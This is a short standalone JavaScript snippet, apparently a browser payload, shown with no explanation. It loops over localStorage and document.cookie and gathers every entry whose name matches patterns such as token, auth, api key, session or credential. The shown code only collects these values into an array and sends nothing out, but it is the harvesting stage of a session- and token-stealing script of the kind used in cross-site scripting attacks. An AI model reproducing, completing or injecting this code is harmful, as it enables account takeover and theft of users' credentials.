(function(){
  var results=[];
  for (var i = 0; i < localStorage.length; i++) {
    var key = localStorage.key(i);
    var value = localStorage.getItem(key) || "";
    if (/token|auth|api.key|session|credential/i.test(key)) results.push(value);
  }
  var cookies = document.cookie.split(";");
  for (var j = 0; j < cookies.length; j++) {
    var key = cookies[j].split("=")[0];
    if (/token|auth|session/i.test(key)) results.push(cookies[j]);
  }
})();
